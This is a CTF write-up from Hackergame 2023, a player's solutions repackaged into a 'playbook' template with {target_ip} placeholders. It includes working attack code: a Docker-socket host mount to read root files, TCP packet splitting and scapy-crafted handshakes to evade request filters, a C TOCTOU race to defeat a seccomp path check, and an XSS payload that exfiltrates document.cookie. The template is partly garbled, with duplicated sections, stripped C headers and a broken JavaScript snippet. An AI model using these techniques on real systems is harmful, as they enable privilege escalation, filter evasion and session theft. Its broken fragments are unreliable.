# Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC92B24FD69CA1FA`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/mariodon/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/mariodon/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

~~又是一年 Hackergame，题目依然高质量，依然对萌新友好，各种梗也依然玩得飞起。~~ 今年题目还是一如既往的有趣，要是明年有空的话还来参加。

## Concept

~~又是一年 Hackergame，题目依然高质量，依然对萌新友好，各种梗也依然玩得飞起。~~ 今年题目还是一如既往的有趣，要是明年有空的话还来参加。

## Objective

Reproduce the documented solution for Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- 无状态码
- Docker for Everyone
- 🪐 流式星球

## Tools

python, file, cyberchef, git, docker, pngcheck, z3

## Phases

### analysis: 组委会模拟器

这题梗玩得飞起，页面也十分精美，以至于没看请求时我还以为是类似 websocket 方式拿了实时生成的数据，F12 发现并不是这样，只是前端延迟显示，那么写个脚本做一下自动撤回。

```python
from datetime import datetime
import time
import requests

COOKIE = {
    "session": ""
}

def get_messages():
    r = requests.post("http://{target_ip}:10021/api/getMessages", cookies=COOKIE)
    r.raise_for_status()
    return r.json()["messages"]

def revoke(msg_ig):
    r = requests.post(
        "http://{target_ip}:10021/api/deleteMessage",
        cookies=COOKIE,
        json={"id": msg_ig},
    )
    r.raise_for_status()
    print(r.json())
    assert r.json()["success"]

def get_flag():
    r = requests.post("http://{target_ip}:10021/api/getflag", cookies=COOKIE)
    r.raise_for_status()
    print(r.json())

msg = get_messages()
start = datetime.now()
for i, m in enumerate(msg):
    if "hack[" in m["text"]:
        while 1:
            now = datetime.now()
            if (now - start).seconds > m["delay"]:
                break
            time.sleep(0.5)
        revoke(i)

get_flag()
```

### analysis: 无状态码

这一问我是手改请求时多删了一个空格无意间触发的。

**Expected:** GET /HTTP/1.1\r\n
Host: example.com\r\n\r\n

### analysis: Docker for Everyone

光看题面以为是暴露了 docker socket 的逃逸题，进了题目发现直接有 host 的 shell。 ~~不过也是控制 docker socket，没差多少~~ docker daemon 是 root 起的，比我们权限高，那总归有办法通过 docker 读。 试了一下 docker cp 没权限，但是能通过挂载方式在容器里访问。

```bash
docker run -it --rm -v /:/tmp/ alpine
cat /tmp/dev/shm/flag
```

### analysis: 🪐 流式星球

先按大小连蒙带猜一共 130 帧左右，然后爆破一下可能的分辨率，选个相对能看点的 640x480 的尺寸导出所有帧凑合看。 ~~嗯，我知道挺惨不忍睹的，能看清 flag 就行。~~

```python
import numpy as np
from PIL import Image

buffer = np.fromfile("video.bin", dtype=np.uint8)

frame_count = 130
frame_height = 200
frame_width = 320

for i in range(frame_height, 1000, 10):
    for j in range(frame_width, 1000, 10):
        if frame_count * i * j * 3 > len(buffer):
            continue
        buffer_new = buffer[: frame_count * i * j * 3].reshape(frame_count, i, j, 3)
        im = Image.fromarray(buffer_new[0])
        im.save(f"{i}x{j}.png")

frame_height = 480
frame_width = 640

buffer_new = buffer[: frame_count * frame_height * frame_width * 3].reshape(
    frame_count, frame_height, frame_width, 3
)

for i in range(frame_count):
    im = Image.fromarray(buffer_new[i])
    im.save(f"{i}.png")
```

### analysis: 我的 POST

规则检测单个 tcp 包里没有 POST 的字符串，那么可以将 POST 拆开来发。

```python
from socket import socket, AF_INET, SOCK_STREAM, SO_REUSEADDR, SOL_SOCKET

HOST, PORT = "{target_ip}", 18080
TOKEN = ""
request = f"ST / HTTP/1.1\r\nHost: {HOST}:{PORT}\r\nContent-Length: 99\r\n\r\n{TOKEN}".encode()
response = ""

with socket(AF_INET, SOCK_STREAM) as sock:
    sock.setsockopt(SOL_SOCKET, SO_REUSEADDR, 1)
    sock.connect((HOST, PORT))
    sock.sendall(b"PO")
    sock.sendall(request)
    while True:
        recv = sock.recv(1024)
        if recv == b"":
            break
        response += recv.decode()
    print(response)
```

### analysis: 我的 GET

规则要求每个包前 50 个字符必须有 GET / HTTP，因为 SYN 不带 GET，所以无法正常握手，造成 Connection Refused 的现象。 看了一下 TCP 包头里有个 data offset，于是打算暴力出奇迹，用 libnetfilter_queue 拦截下外发的包，在数据开头添加 GET / HTTP，修改 data offset，修正完 IP 和 TCP 头里的 checksum 再发出去。这样的效果是，GET / HTTP 会被当作 tcp option 的一部分。不料服务器似乎没见过这种操作，一个劲 RST。 实在没什么办法 debug，于是我进行一个控制变量法，还是每个包头带 GET / HTTP，但是这次从头手搓 TCP 握手了，再试试。 尝试后惊喜地发现，发送 SYN 后服务器 ACK 了！但是由于内核的 TCP 栈没见过正在 ACK 的包，以迅雷不及掩耳的速度回了个 RST，所以我加了个防火墙规则 drop 发出的 RST。 sudo iptables -A OUTPUT -p tcp --tcp-flags RST RST -s 192.168

```python
from scapy.all import *
import random

HTTP_GET = b"GET / HTTP"
SRC_IP = "{target_ip}"
SRC_PORT = random.randint(1024, 65535)
DST_IP = "{target_ip}"
DST_PORT = 18082
TOKEN = ""
HTTP_PAYLOAD = f"POST / HTTP/1.1\r\nHost: {DST_IP}:{DST_PORT}\r\nContent-Length: 99\r\n\r\n{TOKEN}".encode()

ip = IP(src=SRC_IP, dst=DST_IP)
SYN = TCP(
    sport=SRC_PORT, dport=DST_PORT, flags="S", seq=1000, options=[(233, HTTP_GET)]
)
SYNACK = sr1(ip / SYN)

ACK = TCP(
    sport=SRC_PORT,
    dport=DST_PORT,
    flags="A",
    seq=SYN.seq + 1,
    ack=SYNACK.seq + 1,
    options=[(233, HTTP_GET)],
)
send(ip / ACK)

http = TCP(
    sport=SRC_PORT,
    dport=DST_PORT,
    flags="AP",
    seq=SYN.seq + 1,
    ack=SYNACK.seq + 1,
    options=[(233, HTTP_GET)],
)
http.add_payload(HTTP_PAYLOAD)
http.show2()
send(ip / http)
```

**Expected:** OUTPUT -p tcp --tcp-flags RST RST -s 192.

### analysis: 都是 seccomp 的错

题目是由 ~~KDE程序 之一的~~出题人的 crate 修改的。 crate 描述里说了可能被 TOCTOU (Time of check to time of use) 攻击，那么创建一个线程创造 race 即可。 另外比较坑的是 syscall 限制的比较严，甚至 pthread 所使用的 clone3 都不让用。

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 

static char file[100];

static int child_func() {
  for (int i = 0; i < 1000000; ++i) {
    strcpy(file, "/fake");
    strcpy(file, "/flag");
  }
  return 0;
}

int main(int argc, char ** argv) {
  const int STACK_SIZE = 65536;
  char *stack = malloc(STACK_SIZE);
  if (!stack) {
    perror("malloc");
    exit(1);
  }

  strcpy(file, "/fake");

  char buffer[100];
  memset(buffer, 0, 100);

  if (clone(child_func, stack + STACK_SIZE, CLONE_VM | SIGCHLD, NULL) == -1) {
    perror("clone");
    exit(1);
  }

  for (int i = 0; i < 1000; ++i) {
    int fd = open(file, O_RDONLY);
    if (fd == -1) {
      perror("open");
      continue;
    }
    read(fd, &buffer, 100);
    printf("read: %s", buffer);
  }
  return 0;
}
```

### analysis: 微积分计算小练习 2.0

~~难度上看这题才是真正的 2.0。~~ 随便玩玩会发现可以用 \x escape，用双引号可以逃出字符串，那么只要想个办法把要执行的 payload 从一个字数限制相对宽松的地方传进去即可，我用的是 url。 不过用 url 的话 payload 里就不能有被 urlencode 的字符了，比如双引号。 评论 网页 flag 比较长，要分好几次发。拿出来以后用 CyberChef base64 decode + url decode 即可。 看官方 wp 感觉自己走了不少弯路，一个是传 payload 可以用 location.hash 或者是 name，这样就不涉及 urlencode 问题了。 还有就是明明不用把 flag 发回来处理的，用这个 post message 方法是查怎么避开 cors 时看到的，~~不知不觉就用了。~~

Documented artifact:

    function load() {
        window.addEventListener("message", (event) => {
            let flag = event.data;
            const string_to_char_code = ([...string]) => {
                const array = string.map((char) => {
                    return char.charCodeAt(0);
                });
                return array.join(",");
            };
            let part = string_to_char_code(encoded.slice(0, 20));
            window.open(`http://web/result?/onload=f=document.body.firstElementChild.children[3];f.children[1].children[1].value=String.romCharCode(${part});f.children[2].click()`);
        });
        window.open("http://web/result?/onload=window.opener.postMessage(document.cookie,String.fromCharCode(42))");
    }

**Expected:** \x3csvg "+location+"\x3e

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/mariodon/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/mariodon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
